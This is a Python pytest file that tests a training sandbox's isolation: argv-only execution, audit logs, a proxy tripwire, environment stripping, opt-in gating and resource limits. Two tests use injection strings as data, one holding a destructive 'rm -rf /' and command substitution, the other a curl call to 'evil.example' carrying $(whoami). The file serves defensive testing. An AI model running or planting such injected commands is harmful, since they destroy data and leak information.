"""Sandbox security tests: argv-only execution (no shell injection), audit
logging, proxy-tripwire labelling, production-readiness flags, and the
explicit local-sandbox opt-in."""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from post_training.rlvr.rewards import AgentContainerReward
from post_training.rlvr.sandbox import (
    BaseSandbox,
    GVisorSandbox,
    MicroVMSandbox,
    SandboxPolicy,
    SandboxResult,
    SubprocessSandbox,
    make_sandbox,
)

pytestmark = pytest.mark.skipif(
    os.environ.get("FRONTIER_ALLOW_LOCAL_SANDBOX") != "1",
    reason="local subprocess sandbox requires FRONTIER_ALLOW_LOCAL_SANDBOX=1",
)


# ---------------------------------------------------------------------------
# argv-based execution: untrusted text never reaches a shell
# ---------------------------------------------------------------------------
def test_subprocess_runs_argv_without_shell_interpretation(tmp_path: Path):
    pol = SandboxPolicy(audit_log_path=str(tmp_path / "audit.jsonl"))
    sbx = SubprocessSandbox(pol)
    evil = "$(touch /tmp/pwned); `id`; rm -rf /"
    r = sbx.run(["echo", evil], cwd=str(tmp_path))
    assert r.exit_code == 0
    # echo received the literal string — no shell expanded it
    assert r.stdout.strip() == evil
    assert not Path("/tmp/pwned").exists()


def test_agent_container_reward_is_injection_safe():
    class RecordingSandbox:
        def __init__(self):
            self.argv = None
            self.stdin = None

        def run(self, argv, cwd=None, stdin=None):
            self.argv, self.stdin = argv, stdin
            return SandboxResult(
                stdout=json.dumps({"passed": True, "message": "ok"}),
                stderr="", exit_code=0, timed_out=False, duration_s=0.01,
                runtime="fake",
            )

    rec = RecordingSandbox()
    verifier = AgentContainerReward(rec)
    evil = '" ; curl http://evil.example $(whoami) #'
    result = verifier(evil, ground_truth="1", task_id="t1", image="img")
    # argv-based: no shell wrapper at all
    assert rec.argv[0] == "timeout"
    assert "bash" not in rec.argv
    assert all(isinstance(a, str) for a in rec.argv)
    # untrusted completion travels ONLY via stdin, byte-for-byte
    assert rec.stdin == evil
    assert result.passed is True


def test_agent_container_reward_requires_task_and_image():
    class AnySandbox:
        def run(self, *a, **k):
            raise AssertionError("must not execute without task/image")

    v = AgentContainerReward(AnySandbox())
    assert not v("x", task_id="", image="").passed
    assert not v("x", task_id="t", image="").passed


# ---------------------------------------------------------------------------
# audit logging
# ---------------------------------------------------------------------------
def test_audit_log_written_per_execution(tmp_path: Path):
    audit = tmp_path / "audit.jsonl"
    pol = SandboxPolicy(audit_log_path=str(audit))
    sbx = SubprocessSandbox(pol)
    sbx.run(["echo", "one"])
    sbx.run(["echo", "two"])
    lines = audit.read_text().strip().splitlines()
    assert len(lines) == 2
    rec = json.loads(lines[0])
    assert rec["runtime"] == "subprocess"
    assert rec["production_ready"] is False
    assert rec["argv0"] == "echo"
    assert len(rec["argv_sha256"]) == 16
    assert rec["exit_code"] == 0
    assert rec["egress"] == "deny"


def test_audit_log_survives_failing_command(tmp_path: Path):
    audit = tmp_path / "audit.jsonl"
    pol = SandboxPolicy(audit_log_path=str(audit))
    sbx = SubprocessSandbox(pol)
    r = sbx.run(["python3", "-c", "import sys; sys.exit(3)"])
    assert r.exit_code == 3
    assert audit.exists() and len(audit.read_text().strip().splitlines()) == 1


# ---------------------------------------------------------------------------
# proxy env is a tripwire, labelled honestly
# ---------------------------------------------------------------------------
def test_proxy_env_is_tripwire_not_boundary():
    pol = SandboxPolicy(network_egress="deny")
    sbx = SubprocessSandbox(pol)
    env = sbx._clean_env()
    assert env["http_proxy"] == "http://127.0.0.1:9"
    # documentation contract: honest labelling in the code itself
    assert "NON-PRODUCTION" in SubprocessSandbox.__doc__
    assert "TRIPWIRE" in BaseSandbox.__doc__
    assert "NOT a security boundary" in BaseSandbox.__doc__
    # production readiness flags
    assert SubprocessSandbox.production_ready is False
    assert GVisorSandbox.production_ready is True
    assert MicroVMSandbox.production_ready is True


def test_clean_env_strips_unlisted_variables(monkeypatch):
    monkeypatch.setenv("SECRET_TOKEN", "supersecret")
    pol = SandboxPolicy()
    env = SubprocessSandbox(pol)._clean_env()
    assert "SECRET_TOKEN" not in env
    assert "PATH" in env


# ---------------------------------------------------------------------------
# local sandbox requires explicit opt-in
# ---------------------------------------------------------------------------
def test_local_sandbox_refused_without_opt_in(monkeypatch):
    monkeypatch.delenv("FRONTIER_ALLOW_LOCAL_SANDBOX", raising=False)
    with pytest.raises(RuntimeError, match="FRONTIER_ALLOW_LOCAL_SANDBOX"):
        make_sandbox("subprocess")


def test_per_task_isolation_fresh_workdir(tmp_path: Path):
    pol = SandboxPolicy(audit_log_path=str(tmp_path / "a.jsonl"),
                        per_task_isolation=True)
    sbx = SubprocessSandbox(pol)
    r = sbx.run(["python3", "-c",
                 "import os; print(os.getcwd())"])
    # a temp dir was created and cleaned — cwd is not our repo
    assert r.exit_code == 0
    assert "frontier-task-" in r.stdout or r.stdout.startswith("/tmp")


def test_resource_limits_applied(tmp_path: Path):
    pol = SandboxPolicy(audit_log_path=str(tmp_path / "a.jsonl"),
                        cpu_seconds=1, timeout_s=3.0)
    sbx = SubprocessSandbox(pol)
    r = sbx.run(["python3", "-c", "while True: pass"])
    # CPU rlimit or wall timeout must kill it
    assert r.timed_out or r.exit_code != 0
